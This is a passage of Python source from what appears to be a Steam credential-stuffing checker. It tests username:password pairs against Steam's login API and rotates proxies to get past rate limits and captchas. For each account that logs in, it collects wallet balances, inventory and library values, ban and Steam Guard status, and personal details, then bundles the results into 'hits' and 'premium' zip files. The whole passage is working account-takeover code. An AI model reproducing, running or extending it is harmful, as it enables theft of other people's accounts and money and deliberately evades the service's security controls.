        "live_check": auth_note,
        "checked_at": sc.checked_at(),
    }
    cap.update(prices)
    if cap["steam_id"] and cap["account_id"]:
        cap["steam_id3"] = "[U:1:%s]" % cap["account_id"]
    return {k: v for k, v in cap.items() if v is not None}


def check_steam_account(user, password, session=None):
    user = str(user or "").strip()
    if session is not None:
        return _check_once(user, password, session)[0]
    result = None
    for _attempt in range(3):
        proxy = _next_proxy()
        result, stage = _check_once(user, password,
                                    _session(proxy), proxy)
        verdict = result.get("verdict")
        if result.get("alive") or verdict == "wrong_password":
            return result
        if verdict in ("network", "network_timeout",
                       "rate_limited", "captcha"):
            # Connect-tarpitted egress stays bad for a while
            # (600s); rate-limit bench shorter so a good egress
            # returns instead of forcing tarpitted ones.
            _bench_proxy(proxy, 120 if verdict
                         in ("rate_limited", "captcha")
                         else 600)
            # Retry on another egress only when no password
            # attempt was submitted (RSA stage) or Steam
            # explicitly rejected it (rate-limit/captcha
            # eresult). A login-POST timeout is unknown --
            # never resubmit it here; batch retry handles it.
            if stage == "rsa" or verdict in ("rate_limited",
                                             "captcha"):
                continue
        return result
    return result


def _check_once(user, password, s, proxy=None):
    """(result, stage) -- stage rsa = login never submitted."""
    try:
        resp = _req(
            s, "get",
            API + "/IAuthenticationService/"
                  "GetPasswordRSAPublicKey/v1/",
            params={"account_name": user}, timeout=(4, 8))
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return _fail(verdict, "Steam RSA key %s — password "
                     "NOT proven wrong." % type(exc).__name__,
                     user), "rsa"
    rsa = sc.resp_json(resp).get("response") or {}
    if rsa.get("publickey_mod") and proxy:
        with _ROT_LOCK:
            _ROT["good_until"][proxy] = time.time() + 3600
            _ROT["bad_until"].pop(proxy, None)
    if not rsa.get("publickey_mod"):
        classified = sc.classify_error(
            SERVICE, resp.status_code, resp.text or "")
        if classified:
            return _fail(classified[0], classified[1],
                         user), "rsa"
        return _fail("network", "Steam RSA key unavailable "
                     "(HTTP %s) — password NOT proven wrong."
                     % resp.status_code, user), "rsa"
    try:
        encrypted = _rsa_encrypt(password, rsa["publickey_mod"],
                                 rsa["publickey_exp"])
        resp = _req(
            s, "post",
            API + "/IAuthenticationService/"
                  "BeginAuthSessionViaCredentials/v1/",
            data={"account_name": user,
                  "encrypted_password": encrypted,
                  "encryption_timestamp": rsa.get("timestamp"),
                  "remember_login": "false",
                  "platform_type": "2", "persistence": "1",
                  "website_id": "Community"},
            timeout=(4, 10))
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return _fail(verdict, "Steam login %s — password NOT "
                     "proven wrong." % type(exc).__name__,
                     user), "login"
    eresult = _eresult(resp)
    body = sc.resp_json(resp).get("response") or {}
    if eresult == 5 or eresult == 18:
        return _fail("wrong_password",
                     "Steam username/password doesn't match "
                     "(EResult %d %s)."
                     % (eresult, ERESULT.get(eresult, "")),
                     user), "login"
    if eresult in (84, 87, 95, 25):
        return _fail("rate_limited",
                     "Steam rate-limited the login (EResult %d "
                     "%s) — password NOT proven wrong."
                     % (eresult, ERESULT.get(eresult, "")),
                     user), "login"
    if eresult == 101:
        return _fail("captcha", "Steam asked for a captcha "
                     "(EResult 101) — password NOT proven "
                     "wrong.", user), "login"
    if eresult in (43, 51, 17, 73, 114):
        return _fail("login_rejected",
                     "Steam account disabled/suspended/locked "
                     "(EResult %d %s)."
                     % (eresult, ERESULT.get(eresult, "")),
                     user), "login"
    steamid = body.get("steamid")
    if not steamid:
        classified = sc.classify_error(
            SERVICE, resp.status_code, resp.text or "")
        if classified:
            return _fail(classified[0], classified[1],
                         user), "login"
        return _fail("login_rejected",
                     "Steam login HTTP %s EResult %s %s — not "
                     "proven wrong password."
                     % (resp.status_code, eresult,
                        ERESULT.get(eresult, "")), user), "login"
    confirmations = body.get("allowed_confirmations") or []
    guard_types = [c.get("confirmation_type")
                   for c in confirmations
                   if isinstance(c, dict)
                   and c.get("confirmation_type") is not None]
    token = None
    note = "login ok"
    if not guard_types or set(guard_types) == {1}:
        # No Guard: poll once for the access token.
        try:
            time.sleep(min(float(body.get("interval") or 1), 3))
            poll = _req(
                s, "post",
                API + "/IAuthenticationService/"
                      "PollAuthSessionStatus/v1/",
                data={"client_id": body.get("client_id"),
                      "request_id": body.get("request_id")},
                timeout=(4, 8))
            poll_body = sc.resp_json(poll).get("response") or {}
            token = poll_body.get("access_token")
            note += "; token ok" if token else \
                "; poll no token (EResult %s)" % _eresult(poll)
        except Exception as exc:
            note += "; poll %s" % type(exc).__name__
    else:
        note += "; Steam Guard required (%s) — password proven" \
            % ", ".join(GUARD_TYPES.get(t, str(t))
                        for t in guard_types)
    cap = _collect_capture(user, steamid, token, guard_types,
                           note, proxy=proxy)
    return {"alive": True, "verdict": "alive",
            "detail": "Steam login ok%s."
                      % (" (Guard required)"
                         if cap.get("guard_required") else ""),
            "email": user, "capture": cap, "token": None}, "done"


def check_steam_cookies(cookies, source_name=""):
    return _fail("session_expired",
                 "Steam cookie files not supported — "
                 "send user:pass.")


def try_steam_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": "Steam has no TV login.",
            "tried": 0, "account": None}


# 100+ capture rows, hide-missing rendering.
CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("GamesCount", "games_count"), ("Games", "games_names"),
    ("Plan code", "plan_code"), ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Plan unknown", "plan_unknown"), ("On Hold", "on_hold"),
    ("Username", "username"), ("Account name", "account_name"),
    ("Persona name", "persona_name"), ("Real name", "real_name"),
    ("SteamID64", "steam_id"), ("SteamID3", "steam_id3"),
    ("Account ID", "account_id"), ("Custom URL", "custom_url"),
    ("Profile URL", "profile_url"), ("Avatar", "avatar_url"),
    ("Country", "country"), ("Location", "location"),
    ("State code", "state_code"), ("City ID", "city_id"),
    ("Member since", "member_since"),
    ("Account age days", "account_age_days"),
    ("Email", "email_masked"), ("Online state", "online_state"),
    ("Persona state", "persona_state"),
    ("State message", "state_message"),
    ("Privacy", "privacy_state"),
    ("Visibility", "visibility_state"),
    ("Profile public", "profile_public"),
    ("Headline", "headline"), ("Summary", "summary_text"),
    ("Steam rating", "steam_rating"),
    ("Hours played 2wk", "hours_played_2wk"),
    ("Limited account", "limited_account"),
    ("Guard required", "guard_required"),
    ("Guard types", "guard_types"),
    ("Steam Guard status", "steam_guard_status"),
    ("Profile state", "profile_state"),
    ("Comment permission", "comment_permission"),
    ("Last logoff", "last_logoff"),
    ("Persona state flags", "persona_state_flags"),
    ("Avatar medium", "avatar_medium"),
    ("Avatar small", "avatar_small"),
    ("Avatar hash", "avatar_hash"),
    ("Currently playing", "currently_playing"),
    ("Current game ID", "current_game_id"),
    ("Licenses count", "licenses_count"),
    ("Steam points", "steam_points"),
    ("Inventory marketable", "inventory_marketable"),
    ("Inventory tradable", "inventory_tradable"),
    ("Screenshots", "screenshots_count"),
    ("Videos", "videos_count"),
    ("Workshop items", "workshop_count"),
    ("Reviews", "reviews_count"),
    ("Guides", "guides_count"),
    ("Artwork", "artwork_count"),
    ("Top games", "top_games"),
    ("Most played", "most_played_game"),
    ("Total playtime hours", "total_playtime_hours"),
    ("Playtime 2wk hours", "playtime_2weeks_hours"),
    ("Avg playtime hours", "avg_playtime_hours"),
    ("Games never played", "games_never_played"),
    ("Games over 100h", "games_over_100h"),
    ("Games over 10h", "games_over_10h"),
    ("Recent games count", "recent_games_count"),
    ("Recent games", "recent_games"),
    ("Last played", "last_played_game"),
    ("Achievements top", "achievements_top"),
    ("Library value USD", "library_value_usd"),
    ("Library priced games", "library_priced_games"),
    ("Library free games", "library_free_games"),
    ("Most expensive game", "most_expensive_game"),
    ("Game prices top", "game_prices_top"),
    ("Steam level", "steam_level"), ("Player XP", "player_xp"),
    ("XP needed current level", "xp_needed_current_level"),
    ("XP needed to level up", "xp_needed_to_level_up"),
    ("Badges count", "badges_count"),
    ("Foil badges", "foil_badges"), ("Badges XP", "badges_xp"),
    ("Top badge IDs", "top_badges"),
    ("Wallet balance", "wallet_balance"),
    ("Wallet amount", "wallet_amount"),
    ("Wallet currency code", "wallet_currency_code"),
    ("Wishlist count", "wishlist_count"),
    ("Market listings", "market_listings"),
    ("VAC banned", "vac_banned"),
    ("VAC bans", "vac_bans_count"),
    ("Game bans", "game_bans_count"),
    ("Community banned", "community_banned"),
    ("Economy ban", "economy_ban"),
    ("Trade ban", "trade_ban_state"),
    ("Days since last ban", "days_since_last_ban"),
    ("Clean account", "clean_account"),
    ("Friends count", "friends_count"),
    ("Oldest friend since", "oldest_friend_since"),
    ("Newest friend since", "newest_friend_since"),
    ("Groups count", "groups_count"),
    ("Groups", "groups_names"),
    ("Primary group ID", "primary_group_id"),
    ("Inventory Steam items", "inventory_steam_items"),
    ("Inventory CS2 items", "inventory_cs2_items"),
    ("Inventory Dota2 items", "inventory_dota2_items"),
    ("Inventory TF2 items", "inventory_tf2_items"),
    ("Inventory total items", "inventory_total_items"),
    ("Inventory top items", "inventory_top_items"),
    ("Inventory value USD", "inventory_value_usd"),
    ("Inventory priced items", "inventory_priced_items"),
    ("Games appids", "games_appids"),
    ("Extra fields", "extra_fields"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = set()
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "plan_code", "subscription_status",
      "is_premium", "plan_active", "plan_unknown", "on_hold",
      "games_count", "wallet_balance", "wallet_amount",
      "library_value_usd", "clean_account")),
    ("Games", "game", "🎮",
     ("top_games", "most_played_game", "total_playtime_hours",
      "playtime_2weeks_hours", "avg_playtime_hours",
      "games_never_played", "games_over_100h",
      "games_over_10h", "recent_games_count", "recent_games",
      "last_played_game", "achievements_top",
      "library_priced_games", "library_free_games",
      "most_expensive_game", "game_prices_top",
      "games_appids", "games_names")),
    ("Account", "user", "👤",
     ("username", "account_name", "persona_name", "real_name",
      "steam_id", "steam_id3", "account_id", "custom_url",
      "profile_url", "avatar_url", "country", "location",
      "state_code", "city_id", "member_since",
      "account_age_days", "email_masked", "online_state",
      "persona_state", "state_message", "privacy_state",
      "visibility_state", "profile_public", "headline",
      "summary_text", "steam_rating", "hours_played_2wk",
      "limited_account", "profile_state",
      "comment_permission", "last_logoff",
      "persona_state_flags", "avatar_medium", "avatar_small",
      "avatar_hash", "currently_playing", "current_game_id")),
    ("Guard & Bans", "shield", "🛡️",
     ("guard_required", "guard_types", "steam_guard_status",
      "vac_banned", "vac_bans_count", "game_bans_count",
      "community_banned", "economy_ban", "trade_ban_state",
      "days_since_last_ban")),
    ("Level & Badges", "star", "⭐",
     ("steam_level", "player_xp", "xp_needed_current_level",
      "xp_needed_to_level_up", "badges_count", "foil_badges",
      "badges_xp", "top_badges")),
    ("Wallet & Market", "wallet", "👛",
     ("wallet_currency_code", "wishlist_count",
      "market_listings", "licenses_count", "steam_points",
      "inventory_marketable", "inventory_tradable",
      "inventory_steam_items",
      "inventory_cs2_items", "inventory_dota2_items",
      "inventory_tf2_items", "inventory_total_items",
      "inventory_top_items", "inventory_value_usd",
      "inventory_priced_items")),
    ("Friends & Groups", "users", "👥",
     ("friends_count", "oldest_friend_since",
      "newest_friend_since", "groups_count", "groups_names",
      "primary_group_id")),
    ("Check", "key", "🔑",
     ("extra_fields", "login_route", "live_check",
      "checked_at")),
]


def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)


def format_steam_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_steam_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)


def format_steam_progress(done, total, hits=0, premium=0,
                          free=0, failed=0, stage="checking",
                          skipped=0, elapsed_s=None,
                          last_hits=None, bad=None, errors=None,
                          on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits,
                              premium, free, failed, stage,
                              skipped, elapsed_s=elapsed_s,
                              last_hits=last_hits, bad=bad,
                              errors=errors, on_hold=on_hold,
                              expired=expired)


def format_steam_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results, source_name)
